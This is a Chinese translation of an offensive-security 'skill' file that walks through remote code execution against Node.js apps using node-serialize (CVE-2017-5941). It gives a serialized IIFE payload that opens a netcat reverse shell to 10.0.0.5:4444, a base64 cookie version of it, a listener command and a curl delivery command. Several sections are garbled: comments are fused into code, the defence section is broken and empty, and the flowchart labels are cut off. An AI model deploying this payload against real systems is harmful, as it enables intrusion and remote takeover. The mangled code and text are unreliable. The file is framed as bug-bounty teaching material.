---
name: nodejs-deserialization-rce
title: Node.js 反序列化 RCE（`node-serialize`）
description: 通过构造隐藏在序列化 JSON 对象中的恶意立即调用函数表达式（IIFE），利用 Node.js 应用（特别是针对 `node-serialize` 等库）中的不安全反序列化漏洞，实现远程代码执行（RCE）。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [nodejs, rce, deserialization, node-serialize, bug-hunting, iife]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deserialization/nodejs-deserialization-rce/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Node.js 反序列化 RCE（`node-serialize`）

## 使用场景
- 在审计 Node.js Web 应用时，该应用接受 cookie、HTTP 头或 POST 请求体中的 base64 或 JSON 编码载荷，并将其原生地直接传给 `unserialize()` 或类似危险函数。
- 用于演示当使用 `node-serialize` 或历史上存在漏洞的 `serialize-javascript` 版本等库时，看似安全的 JSON 结构如何独特地自然容纳恶意的可执行 JavaScript 工作流程

### 阶段 1：理解 Node.js 序列化（概念）

```javascript
# 概念：与标准的 `JSON.parse()` 直观地限制数据不同，`node-serialize` 1. 普通 JSON.parse() JSON 2. `node-serialize` var serialize = require('node-serialize');
var obj = {
  say: function() { return 'Hello'; }
};
console.log(serialize.serialize(obj));
# 输出：{"say":"_$$ND_FUNC$$_function() { return 'Hello'; }"}
```

### 阶段 2：识别漏洞

```text
# 1. 查找 Cookie 示例 Cookie Cookie: profile=eyJ1c2VybmFtZSI6Il8kJE5EX0ZVTkMkJF9mdW5jdGlvbigpIHsgcmV0dXJuICdCb2InOyB9In0=

# 2. 解码 Base64 { "username": "_$$ND_FUNC$$_function() { return 'Bob'; }" }
```

### 阶段 3：构造 RCE Payload（IIFE）

```javascript
# 概念：1. 恶意函数 var payload = {
    rce: function() {
        require('child_process').exec('nc -e /bin/sh 10.0.0.5 4444');
    }
};

# 2. 序列化 {"rce":"_$$ND_FUNC$$_function() {\n require('child_process').exec('nc -e /bin/sh 10.0.0.5 4444');\n }"}

# 3. 添加 IIFE '()' 这一步至关重要 {"rce":"_$$ND_FUNC$$_function() { require('child_process').exec('nc -e /bin/sh 10.0.0.5 4444'); }()"}

# 4. Base64 编码 eyJyY2UiOiJfJCRORF9GVU5DJSRfZnVuY3Rpb24oKSB7IHJlcXVpcmUoJ2NoaWxkX3Byb2Nlc3MnKS5leGVjKCduYyAtZSAvYmluL3NoIDEwLjAuMC41IDQ0NDQnKTsgfSgpIn0=
```

### 阶段 4：执行

```bash
# 1. 优雅地启动 netcat 监听器
nc -lvnp 4444

# 2. 发送 Payload curl -X GET http://target.com/profile -b "profile=eyJyY2UiOiJfJCRORF9GVU5DJSRfZnVuY3Rpb24oKSB7IHJlcXVpcmUoJ2NoaWxkX3Byb2Nlc3MnKS5leGVjKCduYyAtZSAvYmluL3NoIDEwLjAuMC41IDQ0NDQnKTsgfSgpIn0="

# 3. 接收 Shell 连接 ```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Identify Base64 ] --> B[Decode ]
    B --> C{Does }
    C -->|Yes| D[Inject ]
    C -->|No| E[Move ]
    D --> F[Achieve ]
```


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 及常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典


## 🔵 蓝队检测与防御
- **执行 ****内容 关键概念
| 概念 | 描述 |
|---------|-------------|
| `node-serialize` | |


## 输出格式
```
Node.js 反序列化 RCE — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- OpSecX：[Exploiting Node.js Deserialization Bug for Remote Code Execution](https://opsecx.com/index.php/2017/02/08/exploiting-node-js-deserialization-bug-for-remote-code-execution/)
- NVD：[CVE-2017-5941](https://nvd.nist.gov/vuln/detail/CVE-2017-5941)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deserialization/nodejs-deserialization-rce/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
